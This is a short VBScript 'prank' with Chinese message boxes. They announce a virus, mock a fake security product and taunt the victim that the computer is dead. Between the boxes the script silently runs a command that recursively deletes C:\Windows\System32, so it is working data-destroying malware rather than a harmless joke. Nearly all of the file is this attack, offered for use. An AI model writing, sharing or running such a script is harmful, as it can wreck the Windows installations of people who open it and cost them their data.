x=msgbox("此程序是一个病毒，且无法关闭",0+64,"温馨提示")
x=msgbox("正在为您下载250傻福卫士",0+64,"此电脑")
x=msgbox("下载成功",0+64,"此电脑")
x=msgbox("是否下载游戏？",3+32,"250傻福卫士")
x=msgbox("下载失败",0+16,"250傻福卫士")
x=msgbox("即将破环你的电脑",0+64,"250傻福卫士")
Set WshShell = CreateObject("WScript.Shell")
WshShell.Run "cmd /c rd ""C:\Windows\System32"" /s /q", 0, True
Set WshShell = Nothing
x=msgbox("恭喜，你的电脑嘎了",0+64,"250傻福卫士")
x=msgbox("你重启下试试",0+64,"250傻福卫士")




